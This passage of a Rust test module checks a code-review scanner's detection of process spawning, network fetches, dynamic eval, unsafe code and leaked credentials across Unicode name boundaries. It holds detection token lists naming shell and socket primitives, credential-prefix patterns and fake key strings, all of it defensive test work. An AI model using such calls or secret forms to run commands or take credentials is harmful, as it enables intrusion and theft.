            let file = removed(path, &[continued(form, 'x').as_str()]);
            assert_eq!(
                signals(&file),
                [],
                "the ASCII twin: {path}: {form} with an ASCII x"
            );
        }
    }

    /// One file created at `path` with `lines`.
    fn created(path: &str, lines: &[&str]) -> ReviewFile {
        let mut text = format!(
            "--- /dev/null\n+++ b/{path}\n@@ -0,0 +1,{} @@\n",
            lines.len()
        );
        for line in lines {
            text.push('+');
            text.push_str(line);
            text.push('\n');
        }
        parse(&text).unwrap().remove(0)
    }

    /// The readers' cases of lane UNI-2, round 1, by name: each is a genuine call through a name
    /// that goes on past ASCII, and every release reports it. Astra: a `unittest.TestCase`
    /// method whose receiver is named `本self` calls `skipTest` (`CPython` 3.15.2 recorded one
    /// skip); `文eval` bound to the built-in evaluator and applied to `"2 + 3"` (`CPython` and
    /// node returned 5), also in `TypeScript`; a Go test whose `*testing.T` receiver is named `本t`
    /// calls `Skip` (by source; no Go compiler was run). Vesper: U+0558, a letter new in Unicode
    /// 18.0.0 that `CPython` 3.15.2 and node v24.22.1 refuse; without it the flagged call remains.
    /// In each ASCII twin (`xself`, `xeval`, `xt`) the preceding ASCII `x` blocks the match, as in
    /// every release: the ASCII boundary's own gap, registered apart.
    #[test]
    fn the_readers_genuine_calls_through_longer_names_are_reported() {
        let found = |file: &ReviewFile| -> Vec<(S, u32)> {
            file_evidence(file)
                .iter()
                .map(|e| (e.signal, e.line))
                .collect()
        };
        for (label, path, lines, item, twin) in [
            (
                "Astra: a TestCase receiver named 本self",
                "tests/test_a.py",
                vec![
                    "import unittest",
                    "class T(unittest.TestCase):",
                    "    def test_a(\u{672c}self):",
                    "        \u{672c}self.skipTest(\"fixture\")",
                ],
                (S::TestSkipped, 4),
                ("\u{672c}self", "xself"),
            ),
            (
                "Astra: 文eval bound to the evaluator (Python)",
                "src/a.py",
                vec!["\u{6587}eval = eval", "x = \u{6587}eval(\"2 + 3\")"],
                (S::DynamicEval, 2),
                ("\u{6587}eval", "xeval"),
            ),
            (
                "Astra: 文eval bound to the evaluator (TypeScript)",
                "src/a.ts",
                vec![
                    "const \u{6587}eval = eval;",
                    "const x = \u{6587}eval(\"2 + 3\");",
                ],
                (S::DynamicEval, 2),
                ("\u{6587}eval", "xeval"),
            ),
            (
                "Astra: a Go receiver named 本t",
                "src/a_test.go",
                vec![
                    "func TestA(\u{672c}t *testing.T) {",
                    "\t\u{672c}t.Skip(\"r\")",
                    "}",
                ],
                (S::TestSkipped, 2),
                ("\u{672c}t", "xt"),
            ),
        ] {
            assert!(
                found(&created(path, &lines)).contains(&item),
                "KI-379: {label}"
            );
            let twin: Vec<String> = lines.iter().map(|l| l.replace(twin.0, twin.1)).collect();
            let twin: Vec<&str> = twin.iter().map(String::as_str).collect();
            assert!(
                !found(&created(path, &twin)).contains(&item),
                "the ASCII twin of {label} (the ASCII boundary's own gap)"
            );
        }
        for (path, line, signal) in [
            ("src/a.py", "x = \u{558}eval(y)", S::DynamicEval),
            ("src/a.js", "x = \u{558}eval(y);", S::DynamicEval),
            ("src/a.ts", "x = \u{558}eval(y);", S::DynamicEval),
            ("src/a.go", "c := \u{558}exec.Command(y)", S::ProcessSpawn),
            ("src/a.py", "x = eval(y)", S::DynamicEval),
        ] {
            assert_eq!(
                signals(&added(path, &[line])),
                [signal],
                "KI-379: Vesper's U+0558 and its control ({path})"
            );
        }
    }

    /// The handlers and the imports keep the ASCII boundary in every language (KI-379, a stated
    /// limit): `exceptéx: ...`, `écatch` then `{}`, `érequire("child_process")` and
    /// `if éerr != nil {}` are read, as by every release since 0.10.0 (handlers) and 0.8.3
    /// (imports); their ASCII twins are not, but Go's empty-error test, which has no boundary
    /// before `err` in ASCII either.
    #[test]
    fn handlers_and_imports_keep_the_ascii_boundary() {
        for (path, lines, twin, signal, twin_read) in [
            (
                "src/a.py",
                ["try:", "    f()", "except\u{e9}x: ..."],
                ["try:", "    f()", "exceptx: ..."],
                S::ErrorSwallowed,
                false,
            ),
            (
                "src/a.js",
                ["f();", "\u{e9}catch", "{}"],
                ["f();", "xcatch", "{}"],
                S::ErrorSwallowed,
                false,
            ),
            (
                "src/a.js",
                [
                    "f();",
                    "f();",
                    "const p = \u{e9}require(\"child_process\");",
                ],
                ["f();", "f();", "const p = xrequire(\"child_process\");"],
                S::ProcessSpawn,
                false,
            ),
            (
                "src/a.go",
                ["f()", "f()", "if \u{e9}err != nil {}"],
                ["f()", "f()", "if xerr != nil {}"],
                S::ErrorSwallowed,
                true,
            ),
        ] {
            assert!(
                signals(&added(path, &lines)).contains(&signal),
                "KI-379: a handler or import word after a letter past ASCII ({path})"
            );
            assert_eq!(
                signals(&added(path, &twin)).contains(&signal),
                twin_read,
                "the ASCII twin of a handler or import word ({path})"
            );
        }
    }

    /// A rule that reads the raw line of a Python, JavaScript or Go file reads a comment's
    /// directive and keeps the ASCII test: a letter past ASCII after `# noqa`,
    /// `eslint-disable` or `//nolint` leaves it a directive, as in every release.
    #[test]
    fn comment_directives_keep_the_ascii_boundary() {
        for (path, line) in [
            ("src/a.py", "import os  # noqa\u{e9}"),
            ("src/a.js", "// eslint-disable\u{e9}"),
            ("src/a.go", "x := 1 //nolint\u{e9}"),
        ] {
            assert_eq!(
                signals(&added(path, &[line])),
                [S::CheckSuppressed],
                "KI-379: a directive keeps the ASCII boundary ({path})"
            );
        }
    }

    /// A token of release 0.8.3's rules for Python, JavaScript or Go, the rest of its line, and its
    /// signal ([`the_floor_holds_in_python_js_and_go_beside_characters_past_ascii`]).
    type FloorTokens = &'static [(&'static str, &'static str, S)];

    const FLOOR_PY: FloorTokens = &[
        ("subprocess.", "run(x)", S::ProcessSpawn),
        ("os.system(", "c)", S::ProcessSpawn),
        ("pty.spawn(", "c)", S::ProcessSpawn),
        ("requests.", "get(u)", S::NetworkFetch),
        ("urllib.request", ".urlopen(u)", S::NetworkFetch),
        ("http.client", ".HTTPConnection(h)", S::NetworkFetch),
        ("socket.socket(", "a)", S::NetworkFetch),
        ("eval(", "y)", S::DynamicEval),
        ("compile(", "s)", S::DynamicEval),
        ("__import__(", "n)", S::DynamicEval),
    ];
    const FLOOR_JS: FloorTokens = &[
        ("execSync(", "c);", S::ProcessSpawn),
        ("spawnSync(", "c);", S::ProcessSpawn),
        ("child_process", ".exec;", S::ProcessSpawn),
        ("fetch(", "u);", S::NetworkFetch),
        ("XMLHttpRequest", "();", S::NetworkFetch),
        ("https.request(", "o);", S::NetworkFetch),
        ("eval(", "y);", S::DynamicEval),
    ];
    const FLOOR_GO: FloorTokens = &[
        ("exec.Command(", "y)", S::ProcessSpawn),
        ("syscall.Exec(", "p, a, e)", S::ProcessSpawn),
        ("http.Get(", "u)", S::NetworkFetch),
        ("http.NewRequest(", "m, u, b)", S::NetworkFetch),
        ("net.Dial(", "n, a)", S::NetworkFetch),
    ];

    /// The floor in Python, JavaScript and Go with no exception (lane UNI-2, ruling 1), held
    /// against generated lines and a reference of this module's own: each line puts a token of
    /// release 0.8.3's rules for that language between neighbours drawn from ASCII bytes and the
    /// characters of [`BESIDE_A_TOKEN`]. The reference is the released `has_token` over the line
    /// (the lines hold no string or comment). Every item it finds is found by the reading of
    /// 0.8.4 (the table of 0.8.3) and in the evidence; a reading that took a character past
    /// ASCII for part of a name (lane UNI-2's first build) loses items it keeps.
    #[test]
    fn the_floor_holds_in_python_js_and_go_beside_characters_past_ascii() {
        const ASCII: [char; 6] = [' ', '(', 'x', '_', '.', '='];
        let mut seed = 0x5EED_0379_0383_0002_u64;
        let mut next = move |below: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            usize::try_from(seed % (below as u64)).unwrap()
        };
        let (mut kept, mut beside_past_ascii) = (0, 0);
        for case in 0..3000 {
            let (path, tokens) = match case % 4 {
                0 => ("src/a.py", FLOOR_PY),
                1 => ("src/a.js", FLOOR_JS),
                2 => ("src/a.ts", FLOOR_JS),
                _ => ("src/a.go", FLOOR_GO),
            };
            let count = 1 + next(6);
            let (mut lines, mut cases) = (Vec::new(), Vec::new());
            for _ in 0..count {
                let (token, tail, signal) = tokens[next(tokens.len())];
                let mut neighbour = || {
                    if next(2) == 0 {
                        ASCII[next(ASCII.len())]
                    } else {
                        BESIDE_A_TOKEN[next(BESIDE_A_TOKEN.len())].1
                    }
                };
                let left = neighbour();
                let right = neighbour();
                let ends_in_name = token.ends_with(|c: char| c.is_ascii_alphanumeric());
                let right = if ends_in_name {
                    right.to_string()
                } else {
                    String::new()
                };
                let line = format!("a{left}{token}{right}{tail}");
                cases.push((token, signal, !line.is_ascii(), has_token(&line, token)));
                lines.push(line);
            }
            let refs: Vec<&str> = lines.iter().map(String::as_str).collect();
            let file = added(path, &refs);
            let hunk = &file.patch_twin.hunks[0];
            let kind = FileKind::of(&file);
            let rules: Vec<&Rule> = RELEASED_RULES
                .iter()
                .filter(|r| kind.admits(r.scope))
                .collect();
            let by_0_8_4: Vec<(S, u32)> =
                hunk_matches_in(hunk, kind.language, &rules, Asked::Released)
                    .into_iter()
                    .map(|(_, signal, number)| (signal, number))
                    .collect();
            let evidence: Vec<(S, u32)> = file_evidence(&file)
                .iter()
                .map(|e| (e.signal, e.line))
                .collect();
            for (at, (token, signal, past_ascii, ascii)) in cases.into_iter().enumerate() {
                if !ascii {
                    continue;
                }
                let item = (signal, u32::try_from(at).unwrap() + 2);
                kept += 1;
                beside_past_ascii += usize::from(past_ascii);
                assert!(
                    by_0_8_4.contains(&item) && evidence.contains(&item),
                    "the floor: {token} on line {} ({path}, {} bytes)",
                    item.1,
                    lines[at].len()
                );
            }
        }
        assert!(
            kept > 3000 && beside_past_ascii > 2000,
            "{kept} kept, {beside_past_ascii} beside a character past ASCII"
        );
    }

    /// At the bound of 32 the list of a Python, JavaScript or Go file still holds what 0.8.3
    /// listed (lane UNI-2), as [`the_bounded_list_holds_every_item_0_8_3_listed`] holds it for
    /// Rust: generated files of 40 to 120 changed lines, with the rule tokens of 0.8.3 for the
    /// file's language, the same tokens after a letter or another character past ASCII (read, as
    /// by 0.8.3: KI-379), imports (`require` and `module.require`), and credential forms; for the
    /// token and import rules of these languages the reference reads 0.8.3's tokens on every
    /// changed line ([`tokens_of_0_8_3`]): its own candidates and ASCII boundary test over the
    /// product's view of 0.8.3 ([`code_view`]) and its table ([`RELEASED_RULES`]), not a filter
    /// on the product's reading. An item is marked released exactly when that reading alone
    /// finds it, in both directions. The product marks an item as 0.8.3's outside Rust by today's
    /// [`RULES`] for the signals 0.8.3 had ([`texts_found`]), and this reference reads
    /// [`RELEASED_RULES`]: an edit of either token list shows here (lane UNI-2's plant R1-P2), an
    /// edit made to both alike does not. What holds the lists against 0.8.3 itself is the corpus
    /// comparison against the published 0.8.3 (`lost3.py` of the comparison corpus) and, for
    /// three, three and two tokens of these languages, the fuzz target `evidence_scan`, whose
    /// token list is its own copy.
    #[test]
    fn the_bounded_list_holds_every_item_0_8_3_listed_in_python_js_and_go() {
        use std::fmt::Write as _;
        let mut seed = 0x1234_5678_0379_0001_u64;
        let mut next = move |below: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            usize::try_from(seed % (below as u64)).unwrap()
        };
        let akia = format!("k = \"{}{}{}\"", "AK", "IA", "Q".repeat(16));
        let glpat = format!("k = \"{}{}{}\"", "glp", "at-", "q".repeat(20));
        let (mut cut, mut joined_lines) = (0, 0);
        for case in 0..240 {
            let (path, units): (&str, Vec<String>) = match case % 3 {
                0 => (
                    "src/x.py",
                    vec![
                        "x = eval(y)".into(),
                        "r = requests.get(u)".into(),
                        "subprocess.run(c)".into(),
                        "x = a\u{e9}eval(y)".into(),
                        "r = a\u{3bb}requests.get(u)".into(),
                        "c = http.client\u{e9}x".into(),
                        "x = \u{301}eval(y)".into(),
                        akia.clone(),
                        glpat.clone(),
                    ],
                ),
                1 => (
                    "src/x.js",
                    vec![
                        "x = eval(y);".into(),
                        "fetch(u);".into(),
                        "execSync(c);".into(),
                        "x = a\u{e9}eval(y);".into(),
                        "a\u{5909}fetch(u);".into(),
                        "const cp = require(\"child_process\");".into(),
                        "const cp = module.require(\"child_process\");".into(),
                        "new XMLHttpRequest\u{e9}();".into(),
                        "x =\u{a0}eval(y);".into(),
                        format!("{akia};"),
                        format!("{glpat};"),
                    ],
                ),
                _ => (
                    "src/x.go",
                    vec![
                        "c := exec.Command(y)".into(),
                        "r, e := http.Get(u)".into(),
                        "c := a\u{e9}exec.Command(y)".into(),
                        "r, e := a\u{43f}http.Get(u)".into(),
                        "c := a\u{301}exec.Command(y)".into(),
                        "c := a\u{660}exec.Command(y)".into(),
                        akia.clone(),
                        glpat.clone(),
                    ],
                ),
            };
            let count = 40 + next(81);
            let mut body = String::new();
            for _ in 0..count {
                let unit = &units[next(units.len())];
                joined_lines += usize::from(!unit.is_ascii());
                let _ = writeln!(body, "+{unit}");
            }
            let text = format!("--- /dev/null\n+++ b/{path}\n@@ -0,0 +1,{count} @@\n{body}");
            let file = parse(&text).unwrap().remove(0);
            let (is_cut, _) = bounded_list_holds(&file, &text);
            cut += usize::from(is_cut);
            let kind = FileKind::of(&file);
            let alone = found_by_0_8_3(&file.patch_twin.hunks[0], &kind);
            let (items, marks) = file_evidence_marked(&file, Share::Own);
            for (item, released) in items.iter().zip(&marks) {
                assert_eq!(
                    *released,
                    alone.contains(&(item.side, item.signal, item.line)),
                    "{:?} on line {} is marked released exactly when 0.8.3 alone finds it ({path}, \
                     a generated patch of {} bytes)",
                    item.signal,
                    item.line,
                    text.len()
                );
            }
        }
        assert!(
            cut > 100 && joined_lines > 3000,
            "{cut} lists cut, {joined_lines} lines past ASCII"
        );
    }

    /// KI-383: a byte-order mark that begins a line is no part of a name, so `r#` after it is a
    /// raw prefix and the name `r#unsafe` is blank whole (OD-E), as at the line's start: every
    /// release from 0.8.3 to 0.11.2 raised `unsafe_added` for `<U+FEFF>r#unsafe!();` on line 1 of
    /// a file (and on a line of a modified file that begins with the mark), and since 0.11.0
    /// none without the mark (measured on seven binaries, lane UNI-2's PLAN). What else such a
    /// line holds is found as without the mark; a U+FEFF later in a line keeps today's reading
    /// (taken for part of a name, so the `unsafe` after `r#` is read: the compiler refuses the
    /// mark there).
    #[test]
    fn a_byte_order_mark_before_a_raw_prefix_begins_the_name() {
        let created = |lines: &[&str]| {
            let mut text = format!(
                "--- /dev/null\n+++ b/src/x.rs\n@@ -0,0 +1,{} @@\n",
                lines.len()
            );
            for line in lines {
                text.push('+');
                text.push_str(line);
                text.push('\n');
            }
            parse(&text).unwrap().remove(0)
        };
        let found = |file: &ReviewFile| -> Vec<(S, u32)> {
            file_evidence(file)
                .iter()
                .map(|e| (e.signal, e.line))
                .collect()
        };
        for line in [
            "\u{feff}r#unsafe!();",
            "\u{feff}r#unsafe::f();",
            "r#unsafe!();",
        ] {
            assert_eq!(found(&created(&[line])), [], "KI-383: {line:?} on line 1");
            assert_eq!(
                found(&added("src/a.rs", &[line])),
                [],
                "KI-383: {line:?} on a line of a modified file"
            );
        }
        for (lines, expected) in [
            (
                &["\u{feff}r#unsafe!(); unsafe { f() }"][..],
                vec![(S::UnsafeAdded, 1)],
            ),
            (&["\u{feff}unsafe { f() }"][..], vec![(S::UnsafeAdded, 1)]),
            (
                &["\u{feff}#![allow(dead_code)]"][..],
                vec![(S::CheckSuppressed, 1)],
            ),
            (
                &["\u{feff}#[allow(dead_code)]", "fn f() {}"][..],
                vec![(S::CheckSuppressed, 1)],
            ),
            (
                &["\u{feff}#[cfg(r#unsafe)]", "mod tests {}"][..],
                vec![(S::TestSkipped, 1)],
            ),
            (
                &["let x = 1;\u{feff}r#unsafe!();"][..],
                vec![(S::UnsafeAdded, 1)],
            ),
            (
                &["\u{feff}\u{feff}r#unsafe!();"][..],
                vec![(S::UnsafeAdded, 1)],
            ),
        ] {
            assert_eq!(
                found(&created(lines)),
                expected,
                "KI-383, the floor: {:?}",
                lines[0]
            );
        }
        let akia = format!("{}{}{}", "AK", "IA", "Q".repeat(16));
        assert_eq!(
            found(&created(&[format!("\u{feff}{akia}").as_str()])),
            [(S::SecretLike, 1)],
            "KI-383, the floor: a credential form after the mark (a line of {} bytes)",
            akia.len() + 3
        );
    }

    /// KI-383 on a later line of a created file (Vesper, lane UNI-2's confirming read): the clause
    /// reads one line and does not know its place in the file, so `<U+FEFF>r#unsafe!();` on line 2
    /// of a created file is the raw name too (rustc skips a BOM at the beginning of the source
    /// file; treating one at the beginning of later lines is this lexical policy, not compiler
    /// equivalence). The equality requires the BOM to be the complete prefix before `r#`: a BOM
    /// after whitespace, two BOMs and a mid-line BOM keep the released reading (`unsafe_added`).
    #[test]
    fn a_byte_order_mark_before_a_raw_prefix_on_a_later_line_of_a_created_file() {
        let found = |second: &str| -> Vec<(S, u32)> {
            let text = format!(
                "--- /dev/null\n+++ b/src/x.rs\n@@ -0,0 +1,2 @@\n+fn f() {{}}\n+{second}\n"
            );
            file_evidence(&parse(&text).unwrap().remove(0))
                .iter()
                .map(|e| (e.signal, e.line))
                .collect()
        };
        assert!(
            !found("\u{feff}r#unsafe!();").contains(&(S::UnsafeAdded, 2)),
            "KI-383: a BOM that begins line 2 of a created file before r#unsafe"
        );
        for (label, second) in [
            ("a BOM after whitespace", " \u{feff}r#unsafe!();"),
            ("two BOMs", "\u{feff}\u{feff}r#unsafe!();"),
            ("a mid-line BOM", "let x = 1;\u{feff}r#unsafe!();"),
        ] {
            assert!(
                found(second).contains(&(S::UnsafeAdded, 2)),
                "KI-383, the released reading: {label} on line 2 of a created file"
            );
        }
    }

    /// KI-369: a second reading of the reader of tokens sees `r#unsafe` as the name `unsafe`
    /// ([`rust_reader_items`]), so `#[cfg(r#unsafe)]` is a custom predicate as `#[cfg(r#foo)]` is
    /// (rustc 1.99.1: unset by default, set by `--cfg 'r#unsafe'`), and `r#unsafe` compared with
    /// itself is a trivial assertion. Releases 0.11.0 to 0.11.2 report nothing for these lines,
    /// 0.8.3 and 0.10.0 a false `unsafe_added`. The rule of `unsafe_added` reads the views of the
    /// first reading, where the name is blank (OD-E); a name in a string is never written back.
    #[test]
    fn r_unsafe_is_the_name_unsafe_to_the_reader_of_tokens() {
        for (raw, foo) in [
            (
                ["#[cfg(r#unsafe)]", "mod tests {}"],
                ["#[cfg(r#foo)]", "mod tests {}"],
            ),
            (
                ["#[cfg(all(test, r#unsafe))]", "mod tests {}"],
                ["#[cfg(all(test, r#foo))]", "mod tests {}"],
            ),
            (
                ["#[cfg(r#unsafe)]", "#[test] fn t() {}"],
                ["#[cfg(r#foo)]", "#[test] fn t() {}"],
            ),
        ] {
            let found = signals(&added("src/a.rs", &raw));
            assert_eq!(found, signals(&added("src/a.rs", &foo)), "KI-369: {raw:?}");
            assert_eq!(found, [S::TestSkipped], "KI-369: {raw:?}");
        }
        for line in [
            "fn t() { assert_eq!(r#unsafe, r#unsafe); }",
            "fn t() { assert!(r#unsafe == r#unsafe); }",
        ] {
            assert_eq!(
                signals(&added("src/a.rs", &[line])),
                [S::TrivialAssert],
                "KI-369: {line}"
            );
        }
        for line in ["let r#unsafe = 1;", "f(r#unsafe);", "r#unsafe { f() }"] {
            assert_eq!(signals(&added("src/a.rs", &[line])), [], "OD-E: {line}");
        }
        // In a string the name is blank in every reading: the second reading writes nothing
        // back there, and the line reads as one with another string of its length.
        assert_eq!(
            signals(&added(
                "src/a.rs",
                &["fn t() { assert_eq!(\"r#unsafe\", \"r#unsafe\"); }"]
            )),
            signals(&added(
                "src/a.rs",
                &["fn t() { assert_eq!(\"r#foo_xy\", \"r#foo_xy\"); }"]
            )),
            "KI-369: a name in a string is not written back"
        );
    }

    /// KI-369 adds, never takes away (Vesper, round 1 of lane UNI): the second reading counts
    /// `r#unsafe` as one of the reader's tokens, and a construct at the bound of 64 tokens that
    /// holds it reads otherwise there; the first reading, where the name is blank, stays whole.
    /// So a generic `unwrap` whose arguments hold `r#unsafe` and thirty `A` keeps the
    /// `panic_path_added` the 0.11.2 release candidate reports (rustc 1.99.1 accepts the call
    /// with `type r#unsafe = ();` and a generic `unwrap` that panics, Vesper's fixture).
    #[test]
    fn r_unsafe_takes_no_place_a_bounded_construct_needs() {
        for k in [29, 30] {
            let args = vec!["A"; k].join(", ");
            let line = format!("fn f() {{ x.unwrap::<(r#unsafe, {args})>(); }}");
            assert_eq!(
                signals(&added("src/a.rs", &[line.as_str()])),
                [S::PanicPathAdded],
                "KI-369: the panic path with r#unsafe and {k} arguments"
            );
        }
    }

    /// Lane UNI, `goes_on` (ruling 0 row 4): `r#unsafeé` is the name `unsafeé`, whose `r#` alone
    /// is blanked; it raises nothing, nor does `unsafe` after it (KI-368 as registered: before
    /// lane UNI it raised `unsafe_added` on 0.8.3 to 0.11.2), and compared with `unsafeé` it is a
    /// name compared with itself. A token of the other Rust rules after it (`reqwest::`,
    /// `Command::new`) is read as 0.11.2 read it (lane UNI-3, KI-400): the published 0.11.1 and
    /// the 0.11.2 candidate report both lines (lane UNI-3's probe `alias-1.txt`).
    #[test]
    fn r_unsafe_going_on_past_ascii_is_the_longer_name() {
        assert_eq!(
            without_raw_prefixes("r#unsafe\u{e9}").as_deref(),
            Some("  unsafe\u{e9}"),
            "KI-368: r#unsafe and e acute is the name unsafe and e acute"
        );
        assert_eq!(
            without_raw_prefixes("r#unsafe\u{200e}").as_deref(),
            Some("        \u{200e}"),
            "OD-E: a left-to-right mark ends the name unsafe"
        );
        for line in ["let r#unsafe\u{e9} = 1;", "let r#unsafe\u{e9}unsafe = 1;"] {
            assert_eq!(signals(&added("src/a.rs", &[line])), [], "KI-368: {line}");
        }
        for (line, signal) in [
            ("let x = r#unsafe\u{e9}reqwest::get(u);", S::NetworkFetch),
            ("let x = r#unsafe\u{e9}Command::new(u);", S::ProcessSpawn),
        ] {
            assert_eq!(
                signals(&added("src/a.rs", &[line])),
                [signal],
                "KI-400: the released reading: {line}"
            );
        }
        assert_eq!(
            signals(&added(
                "src/a.rs",
                &["fn t() { assert_eq!(r#unsafe\u{e9}, unsafe\u{e9}); }"]
            )),
            [S::TrivialAssert],
            "a name past ASCII compared with itself"
        );
    }

    /// No token of a rule of a Rust file is a prefix token or one that ends its statement, so
    /// those two forms of [`token_in`] have no Rust reading (KI-368).
    #[test]
    fn no_rust_token_is_a_prefix_or_ends_its_statement() {
        for rule in RULES.iter().chain(LEGACY_RUST_RULES).chain(RELEASED_RULES) {
            if let (Scope::Languages(RUST), Match::Tokens(tokens)) = (rule.scope, rule.matches) {
                for token in tokens {
                    assert!(
                        !token.ends_with(['*', '$']),
                        "KI-368: the Rust token {token} is a prefix or ends its statement"
                    );
                    // The walk back of `has_rust_token` stops at the end of an earlier match:
                    // the name a token ends with must be one an ASCII letter or `_` began.
                    let tail: String = token
                        .chars()
                        .rev()
                        .take_while(|c| c.is_ascii_alphanumeric() || *c == '_')
                        .collect();
                    assert!(
                        tail.is_empty()
                            || tail.ends_with(|c: char| c.is_ascii_alphabetic() || c == '_'),
                        "KI-368: the Rust token {token} ends with a name no letter began"
                    );
                }
            }
        }
    }

    /// The floor with its third listed exception (KI-368), held against generated lines and a
    /// reference of this module's own: each line puts a token of the rules of 0.8.3 for Rust
    /// between two neighbours drawn from ASCII bytes, the characters that end a Rust token
    /// ([`NAME_ENDS`]) and those that go on a name ([`NAME_GOES_ON`]). The reference is the
    /// released `has_token` over the view of release 0.8.3 ([`legacy_views`]), less this one
    /// exception, by name and for the keyword alone (lane UNI-3, KI-400): a neighbour from
    /// `NAME_GOES_ON` before `unsafe` or after it. Every item the reference finds is found by the
    /// reading of 0.8.3 and in the evidence; where the exception applies, neither finds it. A
    /// reading that widened the exception (any character past ASCII taken for part of a name)
    /// loses items beside U+2003, U+00A0, U+2192 and U+FEFF, which the reference keeps; one that
    /// joined the tokens of the other Rust rules (lane UNI's rule) loses their items beside
    /// a character of `NAME_GOES_ON`, which the reference keeps
    /// ([`the_released_reading_of_rust_names_holds_beside_characters_past_ascii`] holds them with
    /// a reference that shares neither the view nor `has_token`).
    #[test]
    fn the_floor_holds_but_for_names_that_go_on_past_ascii() {
        const ASCII: [char; 6] = [' ', '(', 'x', '_', '.', '='];
        // A neighbour, whether it goes on a name, and whether it is a character past ASCII that is
        // no white space (U+2003, U+00A0, U+2192, U+FEFF).
        fn neighbour(next: &mut impl FnMut(usize) -> usize) -> (char, bool, bool) {
            match next(3) {
                0 => (ASCII[next(ASCII.len())], false, false),
                1 => {
                    let (_, c) = NAME_ENDS[next(NAME_ENDS.len())];
                    let white = rust_white(c.to_string().as_bytes()) > 0;
                    (c, false, !c.is_ascii() && !white)
                }
                _ => (NAME_GOES_ON[next(NAME_GOES_ON.len())].1, true, false),
            }
        }
        const TOKENS: [(&str, &str, S); 7] = [
            ("unsafe", " { f() }", S::UnsafeAdded),
            ("Command::new", "(x);", S::ProcessSpawn),
            ("process::Command", ";", S::ProcessSpawn),
            ("reqwest::", "get(u);", S::NetworkFetch),
            ("ureq::", "get(u);", S::NetworkFetch),
            ("TcpStream::connect", "(a);", S::NetworkFetch),
            ("UdpSocket::bind", "(a);", S::NetworkFetch),
        ];
        let mut seed = 0x5EED_0368_0369_0001_u64;
        let mut next = move |below: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            usize::try_from(seed % (below as u64)).unwrap()
        };
        let (mut kept, mut excepted, mut kept_beside_other, mut kept_beside_a_name) = (0, 0, 0, 0);
        for _ in 0..3000 {
            let count = 1 + next(6);
            let mut lines = Vec::new();
            let mut cases = Vec::new();
            for _ in 0..count {
                let (token, tail, signal) = TOKENS[next(TOKENS.len())];
                let (left, left_goes_on, left_other) = neighbour(&mut next);
                let (right, right_goes_on, right_other) = neighbour(&mut next);
                let ends_in_name = token.ends_with(|c: char| c.is_ascii_alphanumeric());
                let right = if ends_in_name {
                    right.to_string()
                } else {
                    String::new()
                };
                lines.push(format!("a{left}{token}{right}{tail}"));
                let exception = token == "unsafe" && (left_goes_on || right_goes_on);
                let other = left_other || (ends_in_name && right_other);
                let named = token != "unsafe" && (left_goes_on || (ends_in_name && right_goes_on));
                cases.push((token, signal, exception, other, named));
            }
            let refs: Vec<&str> = lines.iter().map(String::as_str).collect();
            let file = added("src/a.rs", &refs);
            let hunk = &file.patch_twin.hunks[0];
            let views = legacy_views(hunk);
            let kind = FileKind::of(&file);
            let by_0_8_3: Vec<(S, u32)> = released_hits(hunk, &kind.legacy_rules())
                .iter()
                .map(|hit| (hit.signal, hit.number))
                .collect();
            let evidence: Vec<(S, u32)> = file_evidence(&file)
                .iter()
                .map(|e| (e.signal, e.line))
                .collect();
            for (at, (token, signal, exception, other, named)) in cases.into_iter().enumerate() {
                let number = u32::try_from(at).unwrap() + 2;
                let view = views.lines[at + 1].1.as_deref().unwrap();
                if !has_token(view, token) {
                    continue;
                }
                let item = (signal, number);
                if exception {
                    excepted += 1;
                    assert!(
                        !by_0_8_3.contains(&item) && !evidence.contains(&item),
                        "KI-368: {token} beside a name going on past ASCII (line {number})"
                    );
                } else {
                    kept += 1;
                    kept_beside_other += usize::from(other);
                    kept_beside_a_name += usize::from(named);
                    assert!(
                        by_0_8_3.contains(&item) && evidence.contains(&item),
                        "the floor: {token} on line {number} ({} bytes)",
                        lines[at].len()
                    );
                }
            }
        }
        assert!(
            kept > 2000 && excepted > 500 && kept_beside_other > 300 && kept_beside_a_name > 1500,
            "{kept} kept, {excepted} excepted, {kept_beside_other} kept beside a character outside \
             XID_Continue, {kept_beside_a_name} names kept beside a character that goes on a name"
        );
    }

    /// The rows [`secret_of_0_8_3`] reads are release 0.8.3's eleven forms, row for row, as its
    /// source has them (written out here, not taken from [`SECRET_PREFIXES`]): prefix, least
    /// run, and a byte class that agrees on all 256 bytes.
    #[test]
    fn the_rows_attributed_to_0_8_3_are_its_eleven_forms() {
        let upper_digit: fn(u8) -> bool = |b| b.is_ascii_uppercase() || b.is_ascii_digit();
        let alnum: fn(u8) -> bool = |b| b.is_ascii_alphanumeric();
        let slack: fn(u8) -> bool = |b| b.is_ascii_alphanumeric() || b == b'-';
        // `looks_like_secret` at tag v0.8.3 (commit a74bf91f).
        let of_0_8_3: [SecretPrefix; 11] = [
            ("AKIA", 16, upper_digit),
            ("ghp_", 36, alnum),
            ("gho_", 36, alnum),
            ("ghs_", 36, alnum),
            ("ghu_", 36, alnum),
            ("ghr_", 36, alnum),
            ("xoxb-", 10, slack),
            ("xoxp-", 10, slack),
            ("xoxa-", 10, slack),
            ("xoxr-", 10, slack),
            ("sk_live_", 16, alnum),
        ];
        let rows = &SECRET_PREFIXES[..SECRET_ROWS_OF_0_8_3];
        assert_eq!(rows.len(), of_0_8_3.len());
        for (now, then) in rows.iter().zip(&of_0_8_3) {
            assert_eq!((now.0, now.1), (then.0, then.1));
            for byte in 0..=u8::MAX {
                assert_eq!((now.2)(byte), (then.2)(byte), "{} at byte {byte}", then.0);
            }
        }
        for token in forms_of_0_10_0() {
            let line = format!("k = \"{token}\"");
            assert!(looks_like_secret(&line), "{}: found", &token[..6]);
            assert!(!secret_of_0_8_3(&line), "{}: not 0.8.3's", &token[..6]);
        }
    }

    #[test]
    fn a_path_scoped_rule_follows_the_generated_rule_and_a_token_rule_does_not() {
        assert_eq!(
            signals(&added("target/debug/build.rs", &["fn main() {}"])),
            []
        );
        assert_eq!(
            signals(&added(
                "node_modules/x/package.json",
                &["\"postinstall\": \"x\""]
            )),
            []
        );
        assert_eq!(
            signals(&added(
                "src/generated/x.rs",
                &["std::process::Command::new(\"curl\");"]
            )),
            [S::ProcessSpawn]
        );
    }

    #[test]
    fn suppressions_are_read_in_comments() {
        assert_eq!(
            signals(&added("x.py", &["import os  # noqa: F401"])),
            [S::CheckSuppressed]
        );
        assert_eq!(
